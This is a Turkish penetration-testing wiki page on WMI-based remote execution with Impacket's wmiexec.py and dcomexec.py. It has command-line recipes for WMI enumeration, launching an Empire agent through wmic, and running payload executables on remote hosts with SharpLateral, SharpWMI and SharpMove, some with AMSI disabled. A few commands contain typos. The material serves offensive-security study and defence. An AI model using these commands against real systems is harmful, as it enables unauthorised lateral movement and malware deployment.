# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>Nasıl Çalıştığı Açıklanıyor

Kullanıcı adı ve parolası ya da özeti bilinen ana bilgisayarlarda, WMI kullanılarak işlemler başlatılabilir. Wmiexec, komutları WMI üzerinden yürüterek yarı etkileşimli bir kabuk deneyimi sunar.

**dcomexec.py:** Bu betik, farklı DCOM uç noktalarını kullanarak `wmiexec.py`'ye benzer yarı etkileşimli bir kabuk sunar. Seçilen `-object` değeri uç noktayı belirler; desteklenen nesneler arasında `MMC20.Application`, `ShellWindows` ve `ShellBrowserWindow` bulunur; sonuncusu, özgün anlatımda vurgulanan Shell Browser Window tekniğini sağlar.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>Impacket WMI çıktı alma

`wmiexec.py`, sağlanan yönetici hesabı altında DCOM/WMI üzerinden `Win32_Process.Create` çağrısı yapar. Varsayılan olarak stdout ve stderr çıktısını, adı `__` ile başlayıp hedefin `ADMIN$` paylaşımında bir zaman damgasıyla devam eden geçici bir dosyaya yönlendirir; dosyayı SMB üzerinden okur ve ardından siler. Dolayısıyla çıktıyı almak için DCOM erişiminin yanı sıra uzak işlemin yazabildiği ve SMB üzerinden okunabilen bir paylaşım gerekir. `-share` seçeneği başka bir çıktı paylaşımı belirler; `-nooutput` ise SMB bağlantısı kurmadan ve çıktı almadan komutları yürütür.<sup>[[4]](#references)</sup>

Bu nedenle `ADMIN$` içinde gözlemlenen bir `__` dosyası, hazırlık için bırakılmış bir çalıştırılabilir dosya değil, geçici bir komut sonucu kalıntısı olabilir.<sup>[[4]](#references)[[5]](#references)</sup> Bildirilen vakada ayrıca DCOM/CIM üzerinden çalıştırılan komutlar için [hazırlama ve geri alma amacıyla Windows Kayıt Defteri değerleri](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return) kullanılmıştır; bu, `wmiexec.py`'nin varsayılan SMB çıktı yolu değildir.<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>WMI'nin Temelleri

### <span class="translation-source-anchor" id="namespace"></span>Ad Alanı

Dizin benzeri bir hiyerarşide yapılandırılan WMI'nin en üst düzey kapsayıcısı \root'tur; bunun altında ad alanları olarak adlandırılan ek dizinler düzenlenir.<sup>[[1]](#references)</sup>
Ad alanlarını listeleme komutları:

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

Bir ad alanındaki sınıflar şu komutla listelenebilir:

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### <span class="translation-source-anchor" id="classes"></span>**Sınıflar**

win32_process gibi bir WMI sınıfının adını ve bulunduğu ad alanını bilmek, her türlü WMI işlemi için çok önemlidir.
`win32` ile başlayan sınıfları listeleme komutları:

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

Bir sınıfı çağırma:

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>Yöntemler

WMI sınıflarının bir veya daha fazla yürütülebilir işlevi olan yöntemler çalıştırılabilir.

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>WMI Numaralandırması

### <span class="translation-source-anchor" id="wmi-service-status"></span>WMI Hizmet Durumu

WMI hizmetinin çalışır durumda olup olmadığını doğrulama komutları:

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>Sistem ve İşlem Bilgileri

WMI aracılığıyla sistem ve işlem bilgilerini toplama:

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

Saldırganlar için WMI, sistemler veya etki alanları hakkındaki hassas verileri listelemek için güçlü bir araçtır.<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

Yerel yöneticiler veya oturum açmış kullanıcılar gibi belirli bilgileri almak için WMI'yi uzaktan sorgulamak, komutların dikkatlice oluşturulmasıyla mümkündür.

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**Uzaktan Elle WMI Sorgulama**

Belirli WMI sorguları aracılığıyla uzak bir makinedeki yerel yöneticiler ve oturum açmış kullanıcılar gizlice belirlenebilir. `wmic`, komutları birden fazla düğümde eş zamanlı olarak yürütmek için bir metin dosyasından okuma özelliğini de destekler.<sup>[[1]](#references)</sup>

WMI üzerinden, örneğin bir Empire aracısı dağıtmak üzere uzaktan işlem yürütmek için aşağıdaki komut yapısı kullanılır. Başarılı yürütme, "0" dönüş değeriyle belirtilir:<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

Bu süreç, WMI'nin uzaktan yürütme ve sistemleri listeleme yeteneğini ortaya koyarak hem sistem yönetimi hem de sızma testleri için ne kadar kullanışlı olduğunu gösterir.

## <span class="translation-source-anchor" id="automatic-tools"></span>Otomatik Araçlar

- [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- **Impacket'in `wmiexec`** aracını da kullanabilirsiniz.


## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Kimlik Bilgilerini Kullanarak Windows Makinelerini Ele Geçirme - 3. Bölüm (WMI ve WinRM)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket – dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Impacket Araç Seti Başlangıç Rehberi, 1. Bölüm – Hacking Articles (Internet Archive)](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket – wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender – 3AM Avrupa Okullarını Hedef Aldı](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
